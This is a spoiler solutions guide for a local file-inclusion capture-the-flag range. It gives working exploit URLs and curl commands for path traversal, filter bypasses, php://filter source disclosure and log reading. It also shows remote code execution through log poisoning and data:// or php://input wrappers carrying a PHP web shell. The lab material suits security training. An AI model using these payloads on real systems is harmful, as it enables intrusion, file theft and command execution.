# Solutions — inclusio (File Inclusion range)

Spoilers. Try the challenges first — each has a **Hints** button in-page if you get stuck.
Base URL assumes `http://127.0.0.1:8001`. Flags are neutral on purpose (they don't reveal the technique).
Flags are random for every new container, so they're not listed here: each lab says where its flag comes from.

| # | Challenge | Param | Technique | Flag lives in |
|---|-----------|-------|-----------|------|
| 1 | Page Loader      | `page`     | Absolute path (filter only bans `..`)      | `/flags/load.flag` |
| 2 | File Download    | `file`     | Null-byte suffix bypass (legacy, emulated) | `/flags/download.flag` |
| 3 | Localization     | `locale`   | Nested `....//` (non-recursive strip)      | `/flags/lang.flag` |
| 4 | Document Viewer  | `doc`      | Double URL encoding                        | `/flags/docs.flag` |
| 5 | Template Gallery | `template` | `php://filter` source disclosure           | source of `render/config.php` |
| 6 | Audit Log        | `view`     | LFI → read the access log                  | `audit.log` (leaked token) |
| 7 | Plugin Loader    | `module`   | LFI → RCE via log poisoning                | `$RCE_FLAG` (env) |
| 8 | Theme Proxy      | `src`      | RFI / `data://` wrapper → RCE              | `$RFI_FLAG` (env) |

Submit each flag in the page (or the bar on the landing) — progress is tracked in a cookie.

---

## 1 · Page Loader — absolute path
Relative names load from `pages/`; the filter only bans `..`. An absolute path has no base folder to escape.
```
/load/?page=/flags/load.flag
/load/?page=/etc/passwd
```

## 2 · File Download — null byte
`readfile("pages/".$_GET['file'].".php")`. Cut the appended `.php` with a null byte (emulated legacy behaviour).
```
/download/?file=../../../../flags/download.flag%00
```

## 3 · Localization — nested `....//`
`str_replace('../','',$locale)` runs once. `....//` → `../` after one pass.
```
/lang/?locale=....//....//....//....//flags/lang.flag
```

## 4 · Document Viewer — double URL encoding
The check sees the once-decoded value, then the app `urldecode()`s again. Encode `../` twice.
```
/docs/?doc=%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fflags%252fdocs.flag
```

## 5 · Template Gallery — php://filter
`include()` executes the file, so reading `config.php` runs it and prints nothing. Read the source as base64.
```
/render/?template=php://filter/convert.base64-encode/resource=config.php
# then: echo '<base64>' | base64 -d   → the flag is the 'flag' value
```

## 6 · Audit Log — read the access log
Full traversal, read-only. A login token was logged. Read this feature's seeded Apache log.
```
/audit/?view=../../../log/apache2/audit.log
```

## 7 · Plugin Loader — log poisoning → RCE
Wrappers are blocked, so poison a real file. The User-Agent lands in the access log; include it. Use **single quotes** inside the payload (combined log format escapes double quotes). The flag is in the process env.
```bash
# 1) poison
curl -s -A '<?php system($_GET['"'"'c'"'"']); ?>' http://127.0.0.1:8001/plugins/
# 2) include + run
curl -s 'http://127.0.0.1:8001/plugins/?module=/var/log/apache2/access.log&c=echo%20$RCE_FLAG'
# any command: &c=id , &c=whoami
```

## 8 · Theme Proxy — RFI / wrapper → RCE
`allow_url_include = On`. Carry PHP inline with `data://` — no hosting needed. The flag is in the process env.
```bash
# <?php system($_GET["c"]); ?>  base64 = PD9waHAgc3lzdGVtKCRfR0VUWyJjIl0pOyA/Pg==
curl -s 'http://127.0.0.1:8001/theme/?src=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjIl0pOyA/Pg==&c=echo%20$RFI_FLAG'

# php://input variant:
curl -s 'http://127.0.0.1:8001/theme/?src=php://input&c=id' --data '<?php system($_GET["c"]); ?>'
```
